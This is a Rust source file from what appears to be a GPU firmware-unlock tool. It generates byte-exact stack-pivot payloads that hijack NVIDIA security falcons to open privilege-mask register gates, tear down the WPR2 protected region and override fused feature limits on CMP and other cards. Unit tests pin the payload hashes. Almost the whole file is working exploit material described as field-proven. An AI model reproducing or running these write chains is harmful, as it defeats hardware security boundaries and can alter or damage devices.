/// The value the GA102 safe register must read back after a full traversal.
pub fn ga102_pivot_cycle_expected(count: usize, period: u32, phase: u32, base: u32) -> u32 {
    base.wrapping_add((count as u32 - 2 + phase) % period)
}

/// The field-proven CMP50 stockflow payload, byte-for-byte (fill 0xCBD +
/// PIVOT_STOCKFLOW_WORDS). sha256 0c65b775... = the bytes that unlocked the
/// TU106 bench in pivot attempt 5.
pub fn synth_pivot() -> Vec<u8> {
    let mut p = vec![0u8; V67_SIZE];
    for chunk in p.chunks_exact_mut(4) {
        chunk.copy_from_slice(&0xCBDu32.to_le_bytes());
    }
    for (off, v) in PIVOT_STOCKFLOW_WORDS {
        let o = off as usize;
        assert!(o + 4 <= V67_SIZE, "cmp50 word {off:#x} outside the image");
        p[o..o + 4].copy_from_slice(&v.to_le_bytes());
    }
    p
}

pub const FAMILIES: [&str; 4] = ["tu102", "tu11x", "ga102", "ad102"];

/// Stock AD102 mailbox marker (the Ada four-write payload verdict).
pub const MARKER_AD102: u32 = 0x67B0_0001;
/// AD102 bar1 marker (gpu-unlock-bar1; the eight-card 64G artifact).
pub const MARKER_AD102_BAR1: u32 = 0x67B0_0004;

/// Mechanical write-chain budget per family — how many chained writes the
/// die's frame grammar carries. For the Turing grammar it falls out of the
/// geometry: the chain frames must fit between chain_base (0xff50) and
/// tail_base (0xff80), stride 0x18 → two frames; a third collides with the
/// mutex-release tail (the documented CMP-Gen2 third-write blocker). For
/// the GA/Ada put-list templates the budget is the template's write-slot
/// capacity. This turns the frame-arithmetic boundary into a mechanical
/// check instead of a documented number.
pub fn write_budget(family: &str) -> usize {
    match family {
        "tu102" => {
            let g = Geometry::tu102();
            ((g.tail_base - g.chain_base) / g.stride) as usize
        }
        "tu11x" => 4, // the $r3 write-only-D27 lane carries 1..=4 writes (four-gate standard golden)
        "ga102" => 1, // the plain path = the golden put-list; multi-write = the gate lanes (see budget_table)
        "ad102" => 4, // the 25-word put-list carries exactly four writes
        _ => 0,
    }
}

/// Human-readable per-die budget table (printed on budget refusal). The
/// ga102 gate lanes are all FIELD-PROVEN on the 3060 bench 2026-11-30
/// (attempts B1-B6, docs/evidence/tu106-1f07/ga102-bench/).
pub fn budget_table() -> String {
    let mut t = FAMILIES
        .iter()
        .map(|f| {
            let n = write_budget(f);
            format!("  {f}: {} {} (plain --writes)", n, if n == 1 { "write" } else { "writes" })
        })
        .collect::<Vec<_>>()
        .join("\n");
    t.push_str("\n  ga102 gate lanes (FIELD-PROVEN, GA106 bench 2026-11-30):");
    t.push_str("\n    --gate pivot  2..=59 writes (writes[0] = the PLM flip fixed; 2 = the in-window splice, 3+ = the base-pivot grid; 59/59 delivered, WITNESS 0xc0de2019)");
    t.push_str("\n    --gate six    1..=6 writes (free-form A/V, repeat-last padded; 6/6 delivered, canary a=0xc0de00a5 b=0xc0de00a4)");
    t.push_str("\n    --gate pivot-cycle 3..=59 (the depth validator: single-target mod-32 witness)");
    t.push_str("\n    --gate aon-all 44 writes (default PLM-only AON golden: FEAT/XVE tail/XVE/XP3G/PTRIM/P2P/PMGR gates; #686 fix)");
    t.push_str("\n    >59 writes on ga102 = a second-base-pivot design step (not built)");
    t.push_str("\n  tu11x gate lanes:");
    t.push_str("\n    --gate six    1..=6 writes (replay-green on TU116 plaintext, FIELD-UNPROVEN - no TU11x silicon round yet)");
    t.push_str("\n    pivot         census-closed: no mov-sp carrier (stockflow impossible), no big-imm hop, every negative-imm net stride odd (-0x27/-1/+15) - docs/pivot-research.md");
    t
}

/// Gate preset "ss": the stock per-family unlock write chains. Each list
/// reproduces its pinned payload table byte-for-byte (tests/goldens.rs):
/// tu102 → b0ec9029…, tu11x → 56e5addb… (via synth_four_tu11x_d27; the old
/// 0x7E62 stock-completion golden e33c2c23 is FIELD-DEAD on silicon),
/// ga102 → historical 1-write 2a0aa1f8… (the GA102 default payload is the
/// 44-write PLM-only AON golden 632b6828…, `--gate aon-all`), ad102 → 4-write six-frame golden (default FEAT_PLM +
/// XVE_PLM + RECONFIG_PLM + FEAT_PLM_0 + XVE_D4_PLM + XVE_D0_PLM on the six-write AD10x grammar; the
/// legacy WPR_CFG → FBPA → WPR → FEAT four-write chain 44c36b2d… remains
/// reproducible with literal four-write input to synth_ad102).
/// TU116/TU117: open the four fuse/PCIe PLM gates (DEBUGCTRL_PLM,
/// FLOORSWEEP_PLM, XVE_B_PLM, XP3G_PLM0) for the standard volatile
/// fuse-shadow + clean post-Gen3 FLR flow; no FEAT/SS writes in the payload.
/// TU102: open the FEAT PLM (0x409650) then clear WPR2_HI (0x1fa828).
/// GA10x: open FEAT_OVR_PLM (0x823804); SS0/SS1 are host-side writes after.
/// Ada: FEAT_PLM + XVE_PLM + RECONFIG_PLM + FEAT_PLM_0 + XVE_D4_PLM + XVE_D0_PLM, letting the single
/// default payload serve SS, the OVR race, the XVE/ReBAR routes and the
/// host-side ECC/SR-IOV window without a feat-only marker.
pub fn preset_ss(family: &str) -> Option<Vec<(u32, u32)>> {
    match family {
        "tu102" => Some(vec![(0x0040_9650, 0xffff_ffff), (0x001f_a828, 0)]),
        "tu11x" => Some(vec![
            (0x0002_10e0, 0xffff_ffff), // DEBUGCTRL_PLM
            (0x0002_10dc, 0xffff_ffff), // FLOORSWEEP_PLM
            (0x0008_8ab4, 0xffff_ffff), // XVE_B_PLM
            (0x0008_e1b0, 0xffff_ffff), // XP3G_PLM0
        ]),
        "ga102" => Some(vec![(0x0082_3804, 0xffff_ffff)]),
        "ad102" => Some(vec![
            (0x0082_3804, 0xffff_ffff), // FEAT_PLM
            (0x0008_8ff4, 0xffff_ffff), // XVE_PLM
            (0x0082_00d8, 0xffff_ffff), // RECONFIG_PLM
            (0x0082_3800, 0xffff_ffff), // FEAT_PLM_0 (ECC/row-remap override gate)
            (0x0008_8fec, 0xffff_ffff), // XVE_D4_PLM (SRIOV/ARI unhide, BAR1 override)
            (0x0008_8fe8, 0xffff_ffff), // XVE_D0_PLM (TotalVFs)
        ]),
        _ => None,
    }
}

/// Turing CMP 40HX (`10de:1f0b`) full-unlock (SS + Gen3) payload on the
/// proven TU102 six-write stackpivot grammar (the same `--gate six`
/// construction used on the TU106 bench, 2026-12-03):
///  - write 1 opens FEAT_PLM (`0x409650 <- 0xffffffff`) so the loader can
///    write SS0/SS1 host-side and later close FEAT_PLM itself;
///  - writes 2..4 open the three fuse/PCIe PLM gates the host Gen3 stage
///    needs (`DEBUGCTRL_PLM`, `XVE_B_PLM`, `XP3G_PLM0`; FLOORSWEEP_PLM is
///    intentionally NOT opened in this cut);
///  - writes 5..6 bring WPR2 down (`WPR2_HI <- 0`, `WPR2_LO <- 0x1ffffe00`).
/// SS0/SS1 do not consume payload slots: once FEAT_PLM is open the loader's
/// existing selector phase writes SS0/SS1 host-side and then closes
/// FEAT_PLM to stock `0xffffff8f` with readback before the fuse-shadow host
/// phase. The stackpivot terminal (0xD27/0x1CDD/0x7C43) performs only PRI
/// cleanup + mailbox publish + halt; it does not touch FEAT_PLM or any of
/// the three gates, so they stay open for the host side.
///
/// Canonical CLI preset: `--gate cmp40hx` (aliases: `40hx`, `cmp-gen3`).
pub const CMP40HX_WRITES: [(u32, u32); 6] = [
    (0x0040_9650, 0xffff_ffff), // FEAT_PLM open (host writes SS0/SS1 + closes)
    (0x0002_10e0, 0xffff_ffff), // DEBUGCTRL_PLM
    (0x0008_8ab4, 0xffff_ffff), // XVE_B_PLM
    (0x0008_e1b0, 0xffff_ffff), // XP3G_PLM0
    (0x001f_a828, 0x0000_0000), // WPR2_HI down
    (0x001f_a824, 0x1fff_fe00), // WPR2_LO down (8 GiB FRTS window)
];

/// Backward-compatible alias for the original Gen3-cut constant name.
pub const CMP_GEN3_WRITES: [(u32, u32); 6] = CMP40HX_WRITES;

/// Logical write chain of the CMP 40HX full-unlock (SS + Gen3) payload (six
/// writes, in execution order).
pub fn preset_cmp40hx() -> Vec<(u32, u32)> {
    CMP40HX_WRITES.to_vec()
}

/// Backward-compatible alias.
pub fn preset_cmp_gen3() -> Vec<(u32, u32)> {
    preset_cmp40hx()
}

/// Synthesize the CMP 40HX full-unlock (SS + Gen3) payload on the TU102
/// six-write stackpivot grammar (`--gate six` construction, proven
/// six-stackpivot terminal). `--gate cmp40hx` (aliases `40hx`, `cmp-gen3`)
/// emits exactly these bytes; the loader pins its SHA-256 (see
/// assets/src/manifest.rs and loader/src/cmp_fuse_core.rs) and refuses any
/// other payload when `cmp_gen3` / the CMP 40HX stage is armed.
pub fn synth_cmp40hx() -> Vec<u8> {
    synth_six_tu102(&CMP40HX_WRITES)
}

/// Backward-compatible alias.
pub fn synth_cmp_gen3() -> Vec<u8> {
    synth_cmp40hx()
}

/// Turing 20-series (TU10x) default payload write chain - the 12-write
/// all-gates pivot construction promoted on 2026-12-25 after the TU106
/// reverse TPC probe and 24 SM run proved the 8-gate form end-to-end.
/// The pivot's fixed window prefix performs the first two writes
/// (FEAT_PLM open + SS0); these ten secondary-slot writes carry SS1, the
/// seven gate opens (DEBUGCTRL / XVE_B / XP3G / FLOORSWEEP / PMGR E5C8 /
/// E2B0 / E2B4), and the WPR2 HI/LO teardown. Total = 12 writes.
///
/// Opening all eight PLM gates is what lets any 20-series card use the
/// host TPC unlock/lock-back stage (the TPC shadows live behind
/// FLOORSWEEP_PLM and the sense control behind DEBUGCTRL_PLM).
pub const TU10X_DEFAULT_SECONDARY_WRITES: [(u32, u32); 10] = [
    (0x0040_966c, 0x0000_0008), // SS1
    (0x0002_10e0, 0xffff_ffff), // DEBUGCTRL_PLM
    (0x0008_8ab4, 0xffff_ffff), // XVE_B_PLM
    (0x0008_e1b0, 0xffff_ffff), // XP3G_PLM0
    (0x0002_10dc, 0xffff_ffff), // FLOORSWEEP_PLM (TPC/TTU shadows)
    (0x0000_e5c4, 0xffff_ffff), // PMGR_E5C8_PLM
    (0x0000_e2b0, 0xffff_ffff), // PMGR_E2B0_PLM
    (0x0000_e2b4, 0xffff_ffff), // PMGR_E2B4_PLM
    (0x001f_a828, 0x0000_0000), // WPR2_HI down
    (0x001f_a824, 0x1fff_fe00), // WPR2_LO down
];

/// Full 12-write chain in execution order (fixed FEAT_PLM + SS0 prefix then
/// the ten secondary writes).
pub fn preset_tu10x_default() -> Vec<(u32, u32)> {
    let mut w = Vec::with_capacity(12);
    w.push((0x0040_9650, 0xffff_ffff)); // fixed pivot prefix: FEAT_PLM
    w.push((0x0040_9664, 0x8888_8888)); // fixed pivot prefix: SS0
    w.extend_from_slice(&TU10X_DEFAULT_SECONDARY_WRITES);
    w
}

/// Synthesize the 20-series default payload (sha256 91065d95…, FNV-1a32
/// 0xa3e49685). This is the same 12-write all-gates image the loader now
/// pins as `v67-tu10x-four-plm.bin` (the historical filename is kept for
/// release/stick compatibility).
pub fn synth_tu10x_default() -> Vec<u8> {
    synth_pivot_writes(&TU10X_DEFAULT_SECONDARY_WRITES)
}

/// Gate preset "four": the N-stop paradigm's 4-write research set - the
/// FEAT PLM door (the 1-write unlock), SS0 + SS1 (the rate fields; SS0
/// is the one-write eight-field budget), and the WPR2_HI handoff
/// hygiene clear. This is the chain the 16/40-series can carry without
/// the pivot: 4 executions leave the stock terminal 0x4C below the DMEM
/// top. The plain `ss` preset is the 2-write functional minimum
/// (door + WPR2_HI); this one exists for research, not for unlocking.
pub fn preset_four(family: &str) -> Option<Vec<(u32, u32)>> {
    match family {
        "tu102" | "tu11x" => Some(vec![
            (0x0040_9650, 0xffff_ffff),
            (0x0040_9664, 0x8888_8888),
            (0x0040_966c, 0x8),
            (0x001f_a828, 0),
        ]),
        _ => None,
    }
}

/// Gate preset "restore-ga102": the maximal-restore chain for the no-FLR
/// handoff experiment (the 3060 bench, 2026-11-30). Restores every
/// PL0-readable register the loader SAMPLEs back to its cold value,
/// EXCEPT the unlock triad (FEAT_PLM/SS0/SS1 stay at the unlock values)
/// and the dynamic/read-only registers (0x823808/0x823824 vary per boot;
/// FEAT_READOUT_0/1 are mirrors; FUSE_VER is OTP; the link-training regs
/// vary). The cold values = the bench card's own B1 SAMPLE (10de:2504);
/// other cards regenerate from their own sample output. The fuse-window
/// path is PLM-immune (the flip proved it), so the restores land
/// regardless of door state - the door-smashing is structural, not a
/// step. WPR2 teardown = the tail (the no-FLR blocker: the legacy
/// driver rejects a preexisting WPR2 with STATUS_INSUFFICIENT_RESOURCES).
/// One witness write after the PLM flip marks the chain in CANARY-PRE.
/// 46 writes <= the 59-write base-pivot budget.
pub fn preset_restore_ga102() -> Vec<(u32, u32)> {
    vec![
        (0x8238_04, 0xffff_ffff), // the unlock: FEAT PLM flip (kept open)
        (0x1480, 0xc0de_00f1),    // restore-chain witness (CANARY-PRE reads it)
        // ---- the no-FLR blocker teardown FIRST (write it while the fuse
        // window's path is pristine: the B2/B6 pair proved WPR2 writes
        // stick early; in the 46-write chain with the restores BEFORE the
        // teardown, the WPR2 pair was the only miss - the MMU_LOCK /
        // fuse-space restores in between are the suspected interferers) ----
        (0x1fa8_28, 0x0000_0000), // WPR2 HI clear (disable first)
        (0x1fa8_24, 0x1fff_fe00), // WPR2 LO restore-cold
        // ---- the B1 SAMPLE cold values (10de:2504, stable across boots) ----
        (0x1181_28, 0x0000_8b8f), // GFW_PLM
        (0x1182_34, 0x0000_03ff), // GFW_SCRATCH
        (0x1180_fc, 0x2010_11bf), // PGC6_BSI_SCRATCH15 (handoff state)
        (0x1fa7_c8, 0x0045_cb8f), // MMU_PLM
        (0x1fa8_2c, 0x0010_0000), // MMU_LOCK_LO
        (0x1fa8_30, 0x02ef_fff0), // MMU_LOCK_HI
        (0x8203_f0, 0x0000_0000), // FUSE_OPT_FEAT_OVR_DISABLE
        (0x8200_40, 0x0000_0001), // FUSE_EN_SW_OVERRIDE
        (0x8200_fc, 0xffff_ffff), // FUSE_SS_PLM
        (0x8203_8c, 0x0000_0001), // SECURE_FEAT_OVR_QUADRO_WR
        (0x8202_24, 0x0000_0000), // FUSE_SS_DP
        (0x8205_9c, 0x0000_0000), // FUSE_SS_FFMA
        (0x8207_d4, 0x0000_0000), // FUSE_SS_FMLA16
        (0x8207_d8, 0x0000_0001), // FUSE_SS_FMLA32
        (0x8207_dc, 0x0000_0000), // FUSE_SS_IMLA0
        (0x8207_e0, 0x0000_0000), // FUSE_SS_IMLA1
        (0x8207_e4, 0x0000_0000), // FUSE_SS_IMLA2
        (0x8207_e8, 0x0000_0000), // FUSE_SS_IMLA3
        (0x8207_ec, 0x0000_0001), // FUSE_SS_IMLA4
        (0x8238_00, 0xffff_ff8f), // FEAT row0
        (0x8238_0c, 0x0088_8888), // FEAT_OVR_ECC
        (0x8238_10, 0x002a_aaaa), // FEAT_OVR_ECC_1
        (0x5042_04, 0x0000_0005), // SM_ISSUE_RATE_MODIFIER
        (0x8872_4, 0x0000_0028),  // CYA
        (0x88dc_c, 0x8000_0008),  // CFG
        (0x88ff_4, 0xffff_ff8f),  // XVE_PLM
        (0x88bb_c, 0x0007_fc00),  // BAR1_CAP_MIRROR
        (0x1fa7_c4, 0x0004_cb8f), // WPR_PLM
        (0x1fa7_cc, 0x0004_cb8f), // WPRCFG_PLM
        (0x9a01_48, 0xffff_ff0f), // FBPA_PLM
        (0x8e1b_0, 0xffff_ff8f),  // XP3G PLM0
        (0x8e1b_c, 0xffff_ffcf),  // XP3G PLMC
        (0x8e11_0, 0x0000_0000),  // XP3G OVR0
        (0x8e12_0, 0x0000_0000),  // XP3G VAL0
        (0x8841_c, 0x2036_0500),  // LNK MISC_1
        (0x8861_0, 0x0000_1001),  // LNK VSEC_HIER
        (0x8872_c, 0x0000_0000),  // LNK LTSSM_KICK
        (0x8c04_0, 0x8000_5800),  // LNK LINK_CONFIG_0
        (0x8c2c_0, 0x0000_0001),  // LNK CYA_DISG2
        (0x8238_28, 0x0000_0000), // FEAT row
        (0x8238_2c, 0x0000_0008), // FEAT row
        (0x823b_00, 0x0000_4b8f), // FEAT PL2 gate (cold)
        // ---- the falcon reset tail: synthesize the FLR's falcon cleanup ----
        // the legacy driver's StartDevice chokes on the SEC2/GSP remnants
        // (SEC2_MBOX0=0x15, the booter IMEM/DMEM, the FWSEC image) - the
        // ENG_RESET pulses clear IMEM/DMEM/mailboxes/halt state, leaving
        // both falcons fresh (the post-FLR shape the driver accepts: the
        // AUTH-POST reads after the loader's own resets show CPUCTL=0x10
        // and MBOX=0). THE SEC2 PULSE MUST BE THE ABSOLUTE LAST WRITE:
        // the SEC2 is the executor and the pulse kills the walk. The
        // ENG_RESET bit self-clears (the AUTH-SCAN reads it as 0).
        (0x8400_40, 0x0000_0000), // SEC2 MBOX0 clear (the 0x15 stage remnant)
        (0x8400_44, 0x0000_0000), // SEC2 MBOX1 clear
        (0x1100_40, 0x0000_0000), // GSP MBOX0 clear
        (0x1100_44, 0x0000_0000), // GSP MBOX1 clear
        (0x1103_c0, 0x0000_0001), // GSP ENG_RESET pulse (clears the FWSEC image)
        (0x8403_c0, 0x0000_0001), // SEC2 ENG_RESET pulse (clears the booter; THE FINAL ACT)
    ]
}

/// Gate preset "bar1": the AD102 BAR1-size construction (gpu-unlock-bar1).
/// The size field is the 64MiB<<i table, cross-checked on three stock
/// readbacks: TU106 CFG 0x02 = 256MiB (i=2), AD102 stock CFG 0x9 = 32GiB
/// (i=9 — the FLR "restore to 32 GiB" note), 64GiB = 0xa (i=10, proven).
/// CYA fits `(index-4)<<3` on both observed AD102 points (0x28@32G,
/// 0x30@64G), so any size other than 64GiB is an UNPROVEN 2^n construction
/// (simulation-validated only). Returns None outside the table domain.
pub fn preset_bar1(size_gib: u32) -> Option<(Vec<(u32, u32)>, bool)> {
    if size_gib < 16 || size_gib > 1024 || !size_gib.is_power_of_two() {
        return None;
    }
    let index: u32 = size_gib.trailing_zeros() + 4; // 64MiB << index == size
    let cya = (index - 4) << 3;
    let cfg = 0x8000_0000 | index;
    let writes = vec![
        (0x0008_8724, cya),         // CYA
        (0x0008_8dcc, cfg),         // CFG size index
        (0x0008_8ff4, 0xffff_ffff), // XVE PLM open
        (0x0082_3804, 0xffff_ffff), // FEAT PLM open (keeps the tensor unlock)
    ];
    Some((writes, size_gib == 64))
}

/// Minimal SHA-256 (FIPS 180-4 transcription; the crate stays zero-dep so
/// the digest is hand-rolled — pinned by the known-answer tests below and,
/// indirectly, by the golden payload SHAs in tests/goldens.rs).
pub fn sha256_hex(data: &[u8]) -> String {
    let mut h = [0u32; 8];
    h.copy_from_slice(&[
        0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab,
        0x5be0cd19,
    ]);
    let k: [u32; 64] = [
        0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4,
        0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe,
        0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f,
        0x4a7484aa, 0x5cb0a9dc, 0x76f988da, 0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7,
        0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc,
        0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
        0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070, 0x19a4c116,
        0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
        0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7,
        0xc67178f2,
    ];
    let mut msg = data.to_vec();
    let bitlen = (data.len() as u64) * 8;
    msg.push(0x80);
    while msg.len() % 64 != 56 {
        msg.push(0);
    }
    msg.extend_from_slice(&bitlen.to_be_bytes());
    for block in msg.chunks_exact(64) {
        let mut w = [0u32; 64];
        for i in 0..16 {
            w[i] = u32::from_be_bytes(block[i * 4..i * 4 + 4].try_into().unwrap());
        }
        for i in 16..64 {
            let s0 = w[i - 15].rotate_right(7) ^ w[i - 15].rotate_right(18) ^ (w[i - 15] >> 3);
            let s1 = w[i - 2].rotate_right(17) ^ w[i - 2].rotate_right(19) ^ (w[i - 2] >> 10);
            w[i] = w[i - 16]
                .wrapping_add(s0)
                .wrapping_add(w[i - 7])
                .wrapping_add(s1);
        }
        let (mut a, mut b, mut c, mut d, mut e, mut f, mut g, mut hh) =
            (h[0], h[1], h[2], h[3], h[4], h[5], h[6], h[7]);
        for i in 0..64 {
            let s1 = e.rotate_right(6) ^ e.rotate_right(11) ^ e.rotate_right(25);
            let ch = (e & f) ^ (!e & g);
            let t1 = hh
                .wrapping_add(s1)
                .wrapping_add(ch)
                .wrapping_add(k[i])
                .wrapping_add(w[i]);
            let s0 = a.rotate_right(2) ^ a.rotate_right(13) ^ a.rotate_right(22);
            let maj = (a & b) ^ (a & c) ^ (b & c);
            let t2 = s0.wrapping_add(maj);
            hh = g;
            g = f;
            f = e;
            e = d.wrapping_add(t1);
            d = c;
            c = b;
            b = a;
            a = t1.wrapping_add(t2);
        }
        for (hi, v) in h.iter_mut().zip([a, b, c, d, e, f, g, hh]) {
            *hi = hi.wrapping_add(v);
        }
    }
    h.iter().map(|x| format!("{x:08x}")).collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sha256_known_answers() {
        assert_eq!(
            sha256_hex(b""),
            "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        );
        assert_eq!(
            sha256_hex(b"abc"),
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
        // > one block: 56-byte input forces padding into a second block
        assert_eq!(
            sha256_hex(&[b'a'; 56]),
            "b35439a4ac6f0948b6d6f9e3c6af0f5f590ce20f1bde7090ef7970686ec6738a"
        );
    }

    #[test]
    fn budgets_match_the_frame_arithmetic() {
        assert_eq!(write_budget("tu102"), 2);
        assert_eq!(write_budget("tu11x"), 4);
        assert_eq!(write_budget("ga102"), 1);
        assert_eq!(write_budget("ad102"), 4);
        assert_eq!(write_budget("gb20x"), 0); // no SEC2 carrier, not a family
    }

    #[test]
    fn pivot_golden_writes_reproduce_the_field_proven_payload() {
        // the golden's own 10 secondary writes through the parameterized
        // path must reproduce the field-proven bytes exactly.
        let writes: Vec<(u32, u32)> = [
            (0x40966Cu32, 8u32),
            (0x409650, 0xffff_ff8f),
            (0x8e1b0, 0xffff_ffff),
            (0x8e110, 1),
            (0x8e12c, 0x20_0000),
            (0x8e11c, 4),
            (0x1fa828, 0),
            (0x8403c4, 0xff),
            (0x1fa824, 0x1ffffe00),
            (0x8403c4, 0xff),
        ]
        .iter()
        .copied()
        .collect();
        let p = synth_pivot_writes(&writes);
        assert_eq!(p.len(), V67_SIZE);
        assert_eq!(
            sha256_hex(&p),
            "0c65b775219e08b9b6851e77cfa603d4d2f971e8d778942382dbd94fa57f770b"
        );
    }

    #[test]
    fn pivot_shorter_chain_fills_noop_scratch_writes() {
        // fewer writes: the unused secondary slots become no-op writes to
        // the PBUS software scratch (0x1480 <- 0xCBD) - harmless by
        // construction (the loader's own canary register).
        let writes = vec![(0x40966Cu32, 8u32)];
        let p = synth_pivot_writes(&writes);
        let word = |off: usize| -> u32 {
            u32::from_le_bytes(p[off..off + 4].try_into().unwrap())
        };
        // slot 0 carries the user write
        assert_eq!(word(0xBB20), 8);
        assert_eq!(word(0xBB38), 0x40966C);
        // slot 1 carries the no-op filler
        assert_eq!(word(0xBB4C), 0xCBD);
        assert_eq!(word(0xBB68), 0x1480);
    }

    #[test]
    fn pivot_accepts_an_eleven_write_chain_on_the_pitch_grid() {
        // the >10 splice: pitch V11 lands at V10+0x30 = 0xBCFC (NOT 0xBD00 -
        // the off-by-4 phase shift was the first splice failure mode: the pc
        // consumed the value word), the end-of-chain block moves +0x30, and
        // W10's entry pc (0x10AA @0xBD04) survives as pitch V11's [+0x08].
        let writes = vec![(0x1480u32, 0u32); 11]; // (addr=0x1480, value=0)
        let p = synth_pivot_writes(&writes);
        assert_eq!(p.len(), V67_SIZE);
        let word = |off: usize| -> u32 {
            u32::from_le_bytes(p[off..off + 4].try_into().unwrap())
        };
        // pitch V11 at 0xBCFC: value/addr slots carry write #11 (the no-op)
        assert_eq!(word(0xBCFC), 0);
        assert_eq!(word(0xBD18), 0x1480);
        // the template's structural words
        assert_eq!(word(0xBD04), 0x10AA); // W10 entry pc (dual-role [+0x08])
        assert_eq!(word(0xBD20), 0x1F89); // addr-frame pc
        // the end-of-chain block moved +0x30: pop7 frame regs + bootstrap
        assert_eq!(word(0xBD38), 0x5FF); // tail-pc word (was 0xBD08)
        assert_eq!(word(0xBD48), 0x8E18); // pop7 r3 slot (was 0xBD18)
        assert_eq!(word(0xBD5C), 0xD27); // bootstrap pc (was 0xBD2C)
        assert_eq!(word(0xBD9C), 0x7C43); // park gadget (was 0xBD6C)
    }

    #[test]
    #[should_panic(expected = "capacity is 328")]
    fn pivot_rejects_chains_past_the_window_bound() {
        let writes = vec![(0x1480u32, 0u32); PIVOT_MAX_WRITES + 1];
        let _ = synth_pivot_writes(&writes);
    }

    #[test]
    fn pivot_cycle_chain_encodes_the_depth_residue() {
        // 150 writes: the proven prefix + 140 cycle writes at period 32;
        // the expected final readback is the residue of the LAST write
        let w = pivot_cycle_writes(150, 32, 0, 0xC0DE_1000, 0x1480);
        assert_eq!(w.len(), 150);
        // prefix verbatim
        assert_eq!(w[0], (0x40966C, 8));
        assert_eq!(w[9], (0x1498, 0xC0DE_0005));
        // the cycle: j=0..140, value = 0xC0DE1000 + (j mod 32)
        assert_eq!(w[10], (0x1480, 0xC0DE_1000));
        assert_eq!(w[42], (0x1480, 0xC0DE_1000)); // j=32 -> residue 0
        assert_eq!(w[149], (0x1480, 0xC0DE_100B)); // j=139 -> 139 mod 32 = 11
        assert_eq!(pivot_cycle_expected(150, 32, 0, 0xC0DE_1000), 0xC0DE_100B);
        // a phase shift slides the residue: phase 16 -> final residue
        // (139+16) mod 32 = 27
        assert_eq!(
            pivot_cycle_expected(150, 32, 16, 0xC0DE_1000),
            0xC0DE_101B
        );
    }

    #[test]
    #[should_panic(expected = "outside 11..=")]
    fn pivot_cycle_rejects_sub_prefix_counts() {
        let _ = pivot_cycle_writes(10, 32, 0, 0xC0DE_1000, 0x1480);
    }

    #[test]
    fn pivot_10w_noclose_reproduces_the_field_artifact() {
        // sha256 2036fd08... = the H: payload accepted by the legacy driver
        // stack in-system on the TU106 bench (attempt8; attempt7 GSP-ON was
        // handoff-only - 2026-12-02 evidence-level correction), the no-close
        // form, pinned as a generator golden.
        let p = synth_pivot_10w_noclose();
        assert_eq!(p.len(), V67_SIZE);
        assert_eq!(
            sha256_hex(&p),
            "2036fd081317de844db041607a63a7ee79cf8a1acad1039d74a90a42e57e5421"
        );
    }

    #[test]
    fn pivot_reproduces_the_field_proven_payload() {
        // sha256 0c65b775... = the bytes that unlocked the TU106 bench in
        // pivot attempt 5 (docs/evidence/tu106-1f07/pivot-attempts/
        // attempt5-l3-cmp50-SUCCESS.log) - the pivot architecture's proof
        // payload, pinned as a generator golden.
        let p = synth_pivot();
        assert_eq!(p.len(), V67_SIZE);
        assert_eq!(sha256_hex(&p), "0c65b775219e08b9b6851e77cfa603d4d2f971e8d778942382dbd94fa57f770b");
    }

    #[test]
    fn every_preset_emits_exactly_v67_size() {
        // the field lesson from the 256000-byte generator bug (attempt-5
        // staging): the loader's size gate (EInval) is the backstop, the
        // generator must never need it.
        let geo = Geometry::tu102();
        assert_eq!(synth(&preset_ss("tu102").unwrap(), &geo).len(), V67_SIZE);
        assert_eq!(synth_four_tu11x_d27(&preset_ss("tu11x").unwrap()).len(), V67_SIZE);
        assert_eq!(synth_ga102(&preset_ss("ga102").unwrap()).len(), V67_SIZE);
        assert_eq!(synth_six_ad102(&preset_ss("ad102").unwrap()).len(), V67_SIZE);
        assert_eq!(synth_pivot().len(), V67_SIZE);
        let (w, _) = preset_bar1(64).unwrap();
        assert_eq!(synth_ad102(&w, MARKER_AD102_BAR1).len(), V67_SIZE);
        assert_eq!(synth_pivot().len(), V67_SIZE);
        assert_eq!(synth_pivot_10w_noclose().len(), V67_SIZE);
    }

    #[test]
    fn bar1_table_is_two_to_the_n() {
        let (w, proven) = preset_bar1(64).unwrap();
        assert!(proven);
        assert_eq!(w[0], (0x88724, 0x30));
        assert_eq!(w[1], (0x88dcc, 0x8000_000a));
        // the observed stock words reproduce under the same rule
        let (w, _) = preset_bar1(32).unwrap();
        assert_eq!(w[0], (0x88724, 0x28));
        assert_eq!(w[1], (0x88dcc, 0x8000_0009));
        // 128GiB: constructible, UNPROVEN (beyond the documented table end)
        let (w, proven) = preset_bar1(128).unwrap();
        assert!(!proven);
        assert_eq!(w[0], (0x88724, 0x38));
        assert_eq!(w[1], (0x88dcc, 0x8000_000b));
        assert!(preset_bar1(48).is_none()); // not 2^n
        assert!(preset_bar1(8).is_none()); // below the CYA rule domain
        assert!(preset_bar1(2048).is_none()); // beyond the 4-bit index
    }
}
